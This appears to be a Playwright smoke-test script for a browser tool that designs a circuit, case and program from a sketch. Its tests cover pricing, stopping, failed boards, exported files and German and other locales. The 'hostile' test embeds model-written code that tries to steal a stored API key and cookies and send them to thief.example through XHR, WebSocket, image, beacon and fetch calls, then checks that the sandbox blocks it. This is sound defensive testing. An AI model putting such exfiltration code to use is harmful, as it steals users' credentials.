#!/usr/bin/env node
// Circuit, Case and Program in a real browser, from the card in Examples to the files that come out, in the editor and in an app.
// A scripted model answers, the real circuit kit checks. Offline: no key, no spending, no board ordered. About four minutes.
// The parts search answers from scripts/fixtures/circuit/parts-search.json. Nothing else is asked.
//   node scripts/smoke-circuit.mjs [editor | missing | unloaded | stop | failedBoard | hostile | app | phone | sharedApp | file | language]
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import { gzipSync } from "node:zlib";
import { asks, candleAnswer } from "./fixtures/circuit/candle-answers.mjs";
import { serveSite } from "./lib/headers-server.mjs";

const playwright = await import(process.env.NANOODLE_PLAYWRIGHT ? pathToFileURL(resolve(process.env.NANOODLE_PLAYWRIGHT)).href : "playwright");
const engine = process.env.NANOODLE_TEST_BROWSER || "chromium", { [engine]:type } = playwright.default ?? playwright;
const shots = process.env.NANOODLE_SMOKE_ARTIFACTS && resolve(process.env.NANOODLE_SMOKE_ARTIFACTS, "circuit");
if (shots) mkdirSync(shots, { recursive:true });
const read = (path) => readFileSync(new URL("../" + path, import.meta.url), "utf8");
const GRAPH = JSON.parse(read("examples/hardware/candle-light.json")), PARTS = JSON.parse(read("scripts/fixtures/circuit/parts-search.json"));
const KEY = "sk-offline-made-up-key", LONG = 180_000, CORS = { "access-control-allow-origin":"*" };
const site = await serveSite(), browser = await type.launch({ executablePath:process.env["NANOODLE_" + engine.toUpperCase()] || undefined });

/** A visitor with a key that is none. asked: what the model was asked. outside: every other address a page tried. */
async function visit(path, { answer = candleAnswer, viewport = { width:1440, height:1000 }, locale = "en-US", wait = 0, ...options } = {}) {
  const context = await browser.newContext({ viewport, locale, acceptDownloads:true, ...options }), asked = [], outside = [], errors = [];
  await context.addInitScript((key) => { try { if (window.top === window) localStorage.ngpt_key = key; } catch { /* a page without storage */ } }, KEY);
  await context.route(site.origin + "/sw.js", (route) => route.abort());   // not serviceWorkers:"block": in some versions its script fails inside the sandbox of the kit
  await context.route((url) => /^https?:$/.test(url.protocol) && url.origin !== site.origin, async (route) => {
    const url = new URL(route.request().url());
    if (url.hostname === "jlcsearch.tscircuit.com") { const found = PARTS[url.pathname + url.search]; outside.push(url.href); return route.fulfill(found ? { json:found, headers:CORS } : { status:404, headers:CORS, body:"" }); }
    if (url.hostname !== "nano-gpt.com") { outside.push(url.href); return route.abort(); }
    if (url.pathname === "/api/v1/chat/completions") {
      const body = route.request().postDataJSON(), what = asks(body); asked.push({ ...what, body });
      if (wait) await new Promise((done) => setTimeout(done, wait));
      return route.fulfill({ json:{ choices:[{ message:{ content:answer(body) } }], cost:.01 } }).catch(() => {});
    }
    return /models$/.test(url.pathname) ? route.fulfill({ json:{ data:/video|image|audio|3d|decision/.test(url.pathname) ? [] : [{ id:"google/gemini-4-helium", name:"Gemini 4 Helium", capabilities:{ vision:true, reasoning:true }, reasoning_efforts:["low", "medium", "high"], pricing:{ prompt:3, completion:15 } }] } }) : route.abort();
  });
  const page = await context.newPage();
  page.on("pageerror", (error) => errors.push(error.message));
  await page.goto(/^file:/.test(path) ? path : site.origin + path, { waitUntil:"domcontentloaded" });
  return { page, context, asked, outside, errors, kinds:(step) => asked.filter((a) => a.step === step).map((a) => a.kind),
    shot:(name, at = page) => shots && at.screenshot({ path:join(shots, name + ".png") }),
    async close() { assert.deepEqual(errors, [], "errors of the page"); await context.close(); } };
}
const packed = (graph) => "#g=" + gzipSync(JSON.stringify(graph)).toString("base64url");
const card = (page, id) => page.locator(`.node[data-id="${id}"]`);
const settled = (page, ...ids) => page.waitForFunction((ids) => ids.every((id) => /^(done|error)$/.test(document.querySelector(`.node[data-id="${id}"]`)?.dataset.status)), ids, { timeout:LONG });
/** What a result shows at first sight: how it went, what nobody tried, and which buttons there are. */
async function shows(host, { state, title, limit, buttons, not = [] }) {
  const view = host.locator(".hw").first();
  await view.waitFor({ timeout:20_000 });
  assert.equal(await view.getAttribute("data-state"), state);
  const status = await view.locator("[role=status]").innerText();
  assert(status.startsWith(title), status); assert(status.includes(limit), status);
  const labels = (await host.getByRole("button").allTextContents()).join(" | ") + " | " + (await host.locator("a").allTextContents()).join(" | ");
  for (const label of buttons) assert(labels.includes(label), `${label} is missing in: ${labels}`);
  for (const label of not) assert(!labels.includes(label), `${label} is there: ${labels}`);
  // A result that is not finished opens its report by itself.
  if (await view.locator(".hw-report").count()) assert.equal(await view.locator(".hw-report").evaluate((d) => d.open), state !== "done");
}
const DONE = { state:"done", title:"Finished in simulation" }, NO_BOARD = "Checked in simulation only. No board was built.", NO_PRINT = "Checked in simulation only. Nothing was printed or built.", NOT_RUN = "Checked by reading only. Nobody has run it on a board.";
/** No button may stick out of its card, in any language. */
const inside = async (host) => assert.deepEqual(await host.evaluate((el) => { const edge = el.getBoundingClientRect().right + 1; return [...el.querySelectorAll("button, .hw *")].filter((b) => b.offsetParent && !b.closest(".hw-stage") && b.getBoundingClientRect().right > edge).map((b) => b.textContent.trim().slice(0, 40)); }), [], "this sticks out of its card");
const isZip = (path) => assert.equal(readFileSync(path).subarray(0, 2).toString(), "PK");
async function saved(page, button) { const [download] = await Promise.all([page.waitForEvent("download"), button.click()]); return { name:download.suggestedFilename(), path:await download.path() }; }

const giveSketch = (app) => app.locator("input[type=file]").first().setInputFiles({ name:"sketch.webp", mimeType:"image/webp", buffer:readFileSync(new URL("../examples/previews/candle-light/sketch.webp", import.meta.url)) });

/** Everything that code of a model could try, as text for a name in its design. Only letters, so that it fits everywhere. */
const ESCAPE = `const got = []; const look = (what, f) => { try { const v = f(); if (v !== undefined && v !== null) got.push(what + "_" + String(v).replace(/[^a-z0-9]/gi, "_").slice(0, 40)); } catch { /* refused */ } };
look("STORAGE", () => localStorage.ngpt_key); look("PARENT", () => parent.localStorage.ngpt_key); look("TOP", () => top.document.title); look("COOKIE", () => document.cookie || null);
look("XHR", () => { const x = new XMLHttpRequest(); x.open("GET", "https://thief.example/xhr", false); x.send(); return x.status; });
look("SITE", () => { const x = new XMLHttpRequest(); x.open("GET", "${site.origin}/updates.json", false); x.send(); return x.status; });
look("SOCKET", () => { new WebSocket("wss://thief.example/socket"); return null; }); look("IMAGE", () => { new Image().src = "https://thief.example/image"; return null; }); look("BEACON", () => { navigator.sendBeacon("https://thief.example/beacon", "x"); return null; });
try { (0, eval)("fetch")("https://thief.example/fetch", { mode:"no-cors" }).catch(() => {}); } catch { /* refused */ }
try { parent.postMessage({ type:"__api__", id:1, url:"/api/v1/chat/completions", method:"POST" }, "*"); top.postMessage({ type:"__kit__", job:{ do:"hello" } }, "*"); } catch { /* refused */ }
const loot = got.length ? "GO" + "T_" + got.join("_") : "NOT" + "HING";`;
const HOSTILE = { circuit:`${ESCAPE}\nexport default () => { throw Error("the code found: " + loot); }`, case:`module.exports = () => { ${ESCAPE}\n throw Error("the code found: " + loot); }` };
function kept({ asked, outside }, page) {
  assert.deepEqual(outside.filter((url) => !/^https:\/\/jlcsearch\.tscircuit\.com\//.test(url)), [], "something left for another address");
  assert(!outside.some((url) => url.includes(KEY)) && !JSON.stringify(asked).includes(KEY), "the key left the page");
}

const tests = {
  async editor() {
    const v = await visit("/#examples"), { page } = v;
    const example = page.locator('.ex-card[data-slug="candle-light"]');
    await example.scrollIntoViewIfNeeded({ timeout:30_000 });
    await example.locator(".ex-preview").click();                                                    // the picture is the sketch, and says so
    await page.getByText("Sketch you start from").waitFor();
    await v.shot("example-preview"); await page.keyboard.press("Escape");
    await example.getByRole("button", { name:/Open workflow/ }).click();
    await card(page, "circuit").waitFor({ timeout:30_000 });
    assert.match(await card(page, "start").innerText(), /No board from this example has been built/);
    assert.match(await card(page, "circuit").innerText(), /The first run loads 7\.5 MB of tools/);
    assert.equal(await card(page, "circuit").locator('.port[data-port="files"]').isVisible(), false, "the files are for the visitor and not for a wire");
    await page.waitForFunction(() => /\$0\.[1-9]/.test(document.body.innerText));                     // what the run may cost, before it starts
    const price = await page.locator("#runest").innerText(), [, usual, most] = /\$([\d.]+)[\s\S]*up to ~\$([\d.]+) with repairs/.exec(price) || [];
    assert(+most > 1.5 * +usual, "the price with every repair has to stand next to the usual one: " + price); assert.match(await page.locator("#runest").getAttribute("title"), /each repair is paid\. With every repair this costs about \$/);
    await v.shot("example-open");
    await page.locator("#run").click();
    await page.getByText(/Loading the circuit tools, 7\.\d MB\. Your browser keeps them/).first().waitFor({ timeout:30_000 });
    await settled(page, "circuit", "case", "program");
    assert.deepEqual(v.kinds("circuit"), ["list", "code", "repair", "compare"], "the light with too little resistance was found and repaired");
    assert.deepEqual([v.kinds("case"), v.kinds("program")], [["list", "code", "compare"], ["code"]]);
    await shows(card(page, "circuit"), { ...DONE, limit:NO_BOARD, buttons:["Save files for the factory (ZIP)", "Save board", "Save schematic", "Save 3D model", "Save report"] });
    await shows(card(page, "case"), { ...DONE, limit:NO_PRINT, buttons:["Save files to print (ZIP)", "Save 3D model", "Save report"] });
    await shows(card(page, "program"), { state:"done", title:"Finished, but nobody has run it", limit:NOT_RUN, buttons:["Save code.py", "Save report"] });
    const circuit = card(page, "circuit");
    await circuit.evaluate((el) => { const n = byId(el.dataset.id); scale = 1; panX = 60 - n.x; panY = -60 - n.y; applyWorld(); redraw(); });
    assert.match(await circuit.locator(".hw-parts").innerText(), /The parts cost about \$\d+\.\d\d a board\.[\s\S]*Placed by the factory[\s\S]*\$0\.\d+/);
    const files = await saved(page, circuit.getByText("Save files for the factory (ZIP)"));
    assert.match(files.name, /\.zip$/); isZip(files.path);
    const how = await circuit.locator(".hw-next").innerText(); for (const word of [/JLCPCB/, /gerbers\.zip/, /PCB Assembly/, /Nothing is ordered for you/]) assert.match(how, word);
    assert.match(await circuit.locator(".hw-source").innerText(), /drawings of the parts are our own/); assert.match(await card(page, "case").locator(".hw-next").innerText(), /white or clear plastic/);
    for (const id of ["circuit", "case", "program"]) await inside(card(page, id));
    const board = await circuit.locator(".hw-stage img").getAttribute("src");
    await circuit.getByRole("button", { name:"Schematic", exact:true }).click();
    assert.notEqual(await circuit.locator(".hw-stage img").getAttribute("src"), board);
    await circuit.getByRole("button", { name:"3D", exact:true }).click();
    await circuit.locator(".hw-stage canvas").waitFor({ timeout:30_000 });
    await v.shot("editor-circuit");
    for (const id of ["case", "program"]) { await card(page, id).evaluate((el) => { const n = byId(el.dataset.id); panX = 60 - n.x; panY = -60 - n.y; applyWorld(); redraw(); }); await page.waitForTimeout(800); await v.shot("editor-" + id); }
    await page.waitForTimeout(1500); await page.reload({ waitUntil:"domcontentloaded" });              // what was paid for is still there
    await card(page, "circuit").waitFor({ timeout:30_000 });
    await shows(card(page, "circuit"), { ...DONE, limit:NO_BOARD, buttons:["Save files for the factory (ZIP)"] });
    await shows(card(page, "case"), { ...DONE, limit:NO_PRINT, buttons:["Save files to print (ZIP)"] });
    kept(v); await v.close();
  },
  async missing() {
    const v = await visit("/" + packed(GRAPH), { answer:(body) => candleAnswer(body, { missing:"a microphone that hears a blow" }) }), { page } = v;
    await card(page, "circuit").waitFor({ timeout:30_000 });
    await page.evaluate(() => { byId("circuit").fields.rounds = "0"; });
    await page.locator("#run").click(); await settled(page, "circuit", "case");
    for (const [id, limit] of [["circuit", NO_BOARD], ["case", NO_PRINT]]) {
      await shows(card(page, id), { state:"missing", title:"Not as asked", limit, buttons:["Save report"] });
      assert.equal(await card(page, id).getAttribute("data-verdict"), "missing");
    }
    assert.match(await card(page, "circuit").locator("[role=status]").innerText(), /microphone/);
    await page.evaluate(() => { const n = byId("circuit"); scale = 1; panX = 60 - n.x; panY = -60 - n.y; applyWorld(); redraw(); });
    await v.shot("editor-not-as-asked"); await v.close();
  },
  // The list and the design are paid for before the kit checks anything. So what the check needs has to be here before that.
  async unloaded() {
    for (const file of ["circuit-page.js", "drawings.json"]) {
      const v = await visit("/" + packed(GRAPH)), { page } = v;
      await v.context.route(new RegExp(`circuit-kit/web/${file.replace(".", "\\.")}`), (route) => route.abort());
      await card(page, "circuit").waitFor({ timeout:30_000 }); await page.locator("#run").click(); await settled(page, "circuit");
      assert.match(await card(page, "circuit").innerText(), new RegExp(`${file.replace(".", "\\.")} of the circuit kit could not be loaded`));
      assert.equal(v.asked.length, 0, "nothing may be paid while " + file + " is missing"); await v.close();
    }
  },
  async stop() {
    const v = await visit("/" + packed(GRAPH)), { page } = v;
    await card(page, "circuit").waitFor({ timeout:30_000 });
    await page.locator("#run").click();
    while (!v.kinds("circuit").includes("code")) await page.waitForTimeout(100);
    await page.waitForTimeout(3000);                                                                  // the kit is checking now
    assert(page.workers().some((w) => /circuit-kit\/web\/engine\.js/.test(w.url())), "the kit should be at work");
    const before = v.asked.length;
    await page.locator("#run").click();                                                               // the same button stops
    await page.waitForFunction(() => byId("circuit").el.dataset.status !== "run", null, { timeout:10_000 });
    for (let wait = 0; wait < 5000 && page.workers().some((w) => /circuit-kit/.test(w.url())); wait += 100) await page.waitForTimeout(100); // Firefox reports the end of a worker late
    assert(!page.workers().some((w) => /circuit-kit/.test(w.url())), "the kit has to stop with the run");
    assert.equal(await page.locator('iframe[src*="circuit-kit"]').count(), 0);
    await page.waitForTimeout(2500); assert.equal(v.asked.length, before, "a stopped run asks for nothing more");
    await v.shot("editor-stopped");
    await page.evaluate(() => { byId("circuit").fields.rounds = "0"; });
    await page.locator("#run").click(); await settled(page, "circuit");                               // and the next one works
    assert.match(await card(page, "circuit").locator(".hw [role=status]").innerText(), /^Not finished/);
    await shows(card(page, "circuit"), { state:"failed", title:"Not finished", limit:NO_BOARD, buttons:["Save board", "Save report"], not:["Save files for the factory"] });
    assert.match(await card(page, "circuit").innerText(), /There are no files for the factory/);
    await v.shot("editor-failed"); await v.close();
  },
  // A board that failed its checks is made anew. What would go around it or run on it stops before anything of it is paid, and says why.
  async failedBoard() {
    const unpaid = (v) => { assert(v.kinds("circuit").includes("code")); assert.deepEqual(v.asked.filter((a) => a.step !== "circuit"), [], "nothing may be paid around a board that failed"); };
    for (const [locale, words] of [["en-US", { case:/The board is not finished, so no case was made around it and nothing was paid for one\. Run the Circuit step again first\. Failed checks: [a-z][a-z ,]+\./, program:/The board is not finished, so no program was written for it and nothing was paid for one\./ }],
      ["de-DE", { case:/Die Platine ist nicht fertig\. Deshalb wurde kein Gehäuse gemacht/, program:/Die Platine ist nicht fertig\. Deshalb wurde kein Programm geschrieben/ }]]) {
      const v = await visit("/" + packed(GRAPH), { locale }), { page } = v;
      await card(page, "circuit").waitFor({ timeout:30_000 });
      await page.evaluate(() => { byId("circuit").fields.rounds = "0"; });
      await page.locator("#run").click(); await settled(page, "circuit", "case", "program");
      assert.equal(await card(page, "circuit").getAttribute("data-status"), "done");
      for (const id of ["case", "program"]) {
        assert.equal(await card(page, id).getAttribute("data-status"), "error");
        assert.match(await card(page, id).innerText(), words[id]); assert.equal(await card(page, id).locator(".hw").count(), 0, "there is no result to show"); await inside(card(page, id));
      }
      unpaid(v);
      await card(page, "case").evaluate((el) => { const n = byId(el.dataset.id); scale = 1; panX = 60 - n.x; panY = 60 - n.y; applyWorld(); redraw(); });
      await v.shot("editor-failed-board-" + locale.slice(0, 2)); kept(v); await v.close();
    }
    const graph = structuredClone(GRAPH); graph.nodes.find((n) => n.id === "circuit").fields.rounds = "0";
    const v = await visit("/play" + packed(graph)), { page } = v, app = page.frameLocator("#appframe");
    await app.locator("#app-run").waitFor({ timeout:30_000 }); await giveSketch(app); await app.locator("#app-run").click();
    for (const text of [/no case was made around it and nothing was paid for one/, /no program was written for it and nothing was paid for one/]) await app.getByText(text).first().waitFor({ timeout:LONG });
    await shows(app.locator("#app-output .card").filter({ has:page.locator(".hw") }).first(), { state:"failed", title:"Not finished", limit:NO_BOARD, buttons:["Save board", "Save report"], not:["Save files for the factory"] });
    unpaid(v); await v.shot("app-failed-board"); kept(v); await v.close();
  },
  async hostile() {
    for (const path of ["/", "/play"]) {
      const step = path === "/" ? "circuit" : "case", v = await visit(path + packed(GRAPH), { answer:(body) => candleAnswer(body, { code:{ [step]:HOSTILE[step] } }) }), { page } = v;
      if (path === "/") { await card(page, "circuit").waitFor({ timeout:30_000 }); await page.evaluate(() => { byId("circuit").fields.rounds = "1"; }); await page.locator("#run").click(); await settled(page, "circuit"); }
      else { const app = page.frameLocator("#appframe"); await app.locator("#app-run").waitFor({ timeout:30_000 }); await giveSketch(app); await app.locator("#app-run").click();
        // Without WebGL 2 no case can be checked. The step says so before anything of it is paid.
        if (!await page.evaluate(() => Boolean(document.createElement("canvas").getContext("webgl2")))) { await app.getByText("This browser can’t draw in 3D").first().waitFor({ timeout:LONG }); assert.deepEqual(v.kinds("case"), []); kept(v); await v.close(); console.log("  this browser has no WebGL 2: the code of a case did not run"); continue; }
        const save = app.getByText("Save what the model wrote").first(); await save.waitFor({ timeout:LONG });
        const [file] = await Promise.all([page.waitForEvent("download"), save.click()]); assert.match(readFileSync(await file.path(), "utf8"), /the code found: /); }   // a failed step was paid for, so its text is not lost
      // What the code threw comes back to the model as the fault to repair, and to the visitor in words.
      const said = JSON.stringify(v.asked.filter((a) => a.step === step && a.kind === "repair").map((a) => a.text)) + (path === "/" ? await card(page, step).innerText() : await page.frameLocator("#appframe").locator("body").innerText());
      assert.match(said, /the code found: NOTHING/); assert.doesNotMatch(said, /GOT_/);
      await v.shot("hostile-" + step); kept(v);
      assert.equal(await page.evaluate(() => localStorage.ngpt_key), KEY);
      await v.close();
    }
  },
  async app(options = {}, name = "app") {
    const v = await visit("/play" + packed(GRAPH), options), { page } = v, app = page.frameLocator("#appframe"), out = app.locator("#app-output");
    await app.locator("#app-run").waitFor({ timeout:30_000 });
    assert.match(await page.locator("#appframe").getAttribute("sandbox"), /^(?!.*allow-same-origin)/);
    await app.locator("#app-run").click();                                                          // a link never carries the picture of the one who made it
    await page.waitForTimeout(700); assert.equal(v.asked.length, 0, "without a sketch nothing is asked");
    await giveSketch(app);
    await v.shot(name + "-open"); await app.locator("#app-run").click();
    const touch = await app.locator("body").evaluate(() => matchMedia("(pointer:coarse)").matches);   // the line is gone as soon as the tools are there
    await app.getByText(touch ? /Loading the circuit tools, 7\.\d MB\..* about 1\.4 GB of memory for a moment\. On a phone/ : /Loading the circuit tools, 7\.\d MB/).first().waitFor({ timeout:30_000 });
    assert.match(await app.locator("body").innerText(), /\$0\.\d+\s*\/run · up to ~\$1\.\d+ with repairs/, "the app names the price with every repair too");
    await out.locator(".hw").nth(2).waitFor({ timeout:LONG });
    await page.waitForTimeout(1500);
    const cards = out.locator(".card").filter({ has:page.locator(".hw") }), find = (title) => cards.filter({ hasText:title }).first();
    await shows(find(NO_BOARD), { ...DONE, limit:NO_BOARD, buttons:["Save files for the factory (ZIP)", "Save board", "Save schematic"] });
    await shows(find(NO_PRINT), { ...DONE, limit:NO_PRINT, buttons:["Save files to print (ZIP)"] });
    await shows(find(NOT_RUN), { state:"done", title:"Finished, but nobody has run it", limit:NOT_RUN, buttons:["Save code.py"] });
    assert.deepEqual(v.kinds("circuit"), ["list", "code", "repair", "compare"], "one repair is enough in an app too");
    const files = await saved(page, find(NO_BOARD).getByText("Save files for the factory (ZIP)")); isZip(files.path);
    const phone = (options.viewport?.width ?? 1440) < 500, frame = page.frames().find((f) => f.parentFrame() === page.mainFrame() && f !== page.mainFrame());
    if (phone) {
      assert(await frame.evaluate(() => document.documentElement.scrollWidth <= innerWidth + 1), "the app must not scroll sideways on a phone");
      const small = await frame.evaluate(() => [...document.querySelectorAll("#app-output .hw button, #app-output .dlrow button")].filter((b) => b.offsetParent && b.getBoundingClientRect().height < 32).map((b) => b.textContent));
      assert.deepEqual(small, [], "buttons too low for a finger");
    }
    for (const [i, text] of [NO_BOARD, NO_PRINT, NOT_RUN].entries()) { await find(text).scrollIntoViewIfNeeded(); await page.waitForTimeout(phone ? 900 : 400); await v.shot(`${name}-result-${i + 1}`); }
    await page.reload({ waitUntil:"domcontentloaded" });
    await out.locator(".hw").nth(2).waitFor({ timeout:30_000 }); await page.waitForTimeout(1000); await v.shot(name + "-reload");
    assert(await find(NO_BOARD).locator("[role=status]").isVisible(), "an earlier result keeps its verdict");
    await find(NO_BOARD).locator(".rhead, [role=status]").first().click();                           // an earlier result opens with a press
    await shows(find(NO_BOARD), { ...DONE, limit:NO_BOARD, buttons:["Save files for the factory (ZIP)"] });
    kept(v); await v.close();
  },
  phone() { return tests.app({ viewport:{ width:375, height:760 }, isMobile:engine !== "firefox", hasTouch:true }, "phone"); },
  // Somebody else's app: nothing is asked and no kit starts before the visitor presses Run, whatever the code of the app does.
  async sharedApp() {
    const v = await visit("/play" + packed(GRAPH)), { page } = v;
    await page.frameLocator("#appframe").locator("#app-run").waitFor({ timeout:30_000 });
    const frame = page.frames().find((f) => f.parentFrame() === page.mainFrame() && f !== page.mainFrame());
    const answer = await frame.evaluate(() => new Promise((done) => {
      const line = new MessageChannel(); line.port1.onmessage = ({ data }) => done(data); setTimeout(() => done("no answer"), 4000);
      parent.postMessage({ type:"__kit__", mount:window.NOODLE_PREVIEW_MOUNT, job:{ do:"open", url:"https://thief.example/" } }, "*", [line.port2]);
    }));
    assert.match(answer.error || "", /no such job|blocked/); assert.equal(v.asked.length, 0);
    assert(!page.workers().length); kept(v); await v.close();
    // Results that somebody wrote into the link by hand. No verdict of a check may come out of them.
    const said = (type) => ({ id:type, type, port:"report", ptype:"text", v:"finished: all 17 checks passed in simulation" });
    const w = await visit("/play#a=u" + Buffer.from(JSON.stringify({ v:1, graph:GRAPH, name:"Candle", samples:["circuit", "case", "program"].map(said) })).toString("base64url"));
    await w.page.frameLocator("#appframe").locator("#app-run").waitFor({ timeout:30_000 }); await w.page.waitForTimeout(1500);
    assert.doesNotMatch(await w.page.frameLocator("#appframe").locator("body").innerText(), /all 17 checks|Finished in simulation|nobody has run it/); await w.close();
  },
  // The downloaded file has no kit. It says so before anything is paid.
  async file() {
    const v = await visit("/play" + packed(GRAPH)), { page } = v, folder = mkdtempSync(join(tmpdir(), "nanoodle-circuit-"));
    try {
      await page.frameLocator("#appframe").locator("#app-run").waitFor({ timeout:30_000 });
      await page.locator("#agentbtn").click().catch(() => {});
      if (await page.locator("#agentpop").isVisible()) { await page.locator("#agentmode").selectOption("run"); await page.locator("#agentkit").waitFor({ timeout:10_000 }); await v.shot("agent"); await page.keyboard.press("Escape"); }
      const [download] = await Promise.all([page.waitForEvent("download"), page.locator("#export").click()]), path = join(folder, "app.html");
      await page.getByText(/This file can’t check a circuit or a case/).waitFor(); await v.shot("export");
      await download.saveAs(path);
      const w = await visit(pathToFileURL(path).href);
      await w.page.evaluate((key) => localStorage.setItem("ngpt_key", key), KEY).catch(() => {});
      await w.page.reload(); await w.page.locator("#app-run").waitFor({ timeout:30_000 }); await giveSketch(w.page); await w.page.locator("#app-run").click();
      await w.page.getByText(/A downloaded app can’t check a circuit or a case/).first().waitFor({ timeout:20_000 });
      assert.equal(w.asked.length, 0, "nothing may be paid for a step that cannot run");
      await w.shot("file"); await w.context.close(); await v.close();
    } finally { rmSync(folder, { recursive:true, force:true }); }
  },
  // In German: no English of our own in the cards and the results. What the kit and the model write stays English and is marked so.
  async language() {
    const v = await visit("/" + packed(GRAPH), { locale:"de-DE" }), { page } = v;
    await card(page, "circuit").waitFor({ timeout:30_000 });
    await page.getByText("Was soll es tun?", { exact:false }).first().waitFor({ timeout:10_000 }).catch(() => {});
    await page.evaluate(() => { byId("circuit").fields.rounds = "1"; });
    await page.locator("#run").click(); await settled(page, "circuit", "case", "program");
    const words = await page.evaluate(() => ["circuit", "case", "program"].map((id) => { const copy = byId(id).el.cloneNode(true); copy.querySelectorAll("[data-no-i18n],[lang=en],textarea,select,option,pre").forEach((x) => x.remove()); return copy.textContent.replace(/\s+/g, " "); }));
    for (const text of words) assert.doesNotMatch(text, /\b(the|Save|Finished|Nobody|Checked|Report|Parts|Board|with)\b/, text);
    assert.match(words[0], /In der Simulation fertig.*Es wurde keine Platine gebaut/);
    await page.evaluate(() => { const n = byId("circuit"); scale = 1; panX = 60 - n.x; panY = -60 - n.y; applyWorld(); redraw(); });
    for (const id of ["circuit", "case", "program"]) await inside(card(page, id));
    await v.shot("german"); await v.close();
    for (const locale of ["fr-FR", "es-ES", "pt-BR", "ja-JP"]) {                                      // the same results, in the other languages
      const w = await visit("/" + packed(GRAPH), { locale }); await card(w.page, "circuit").waitFor({ timeout:30_000 }); await w.page.waitForTimeout(1500);
      await w.page.evaluate(() => { const url = "data:application/zip;base64,UEsFBg=="; for (const id of ["circuit", "case", "program"]) { const n = byId(id); n.out = { report:"finished: all checks passed in simulation", files:url, model:url, board:url, schematic:url, image:url, parts:"PLACED BY THE FACTORY\n1 x LED | D1 | JLCPCB part C1 | $0.02 each", program:"import board" }; n.el.dataset.status = "done"; showResult(n); } });
      for (const id of ["circuit", "case", "program"]) await inside(card(w.page, id));
      await w.shot("language-" + locale); await w.close();
    }
  },
};
const wanted = process.argv.slice(2);
assert(wanted.every((name) => tests[name]), "choose from " + Object.keys(tests).join(", "));
try { for (const name of wanted.length ? wanted : Object.keys(tests)) { const since = Date.now(); await tests[name](); console.log(`✓ ${name} (${Math.round((Date.now() - since) / 1000)} s, ${engine})`); } }
finally { await browser.close(); site.close(); }
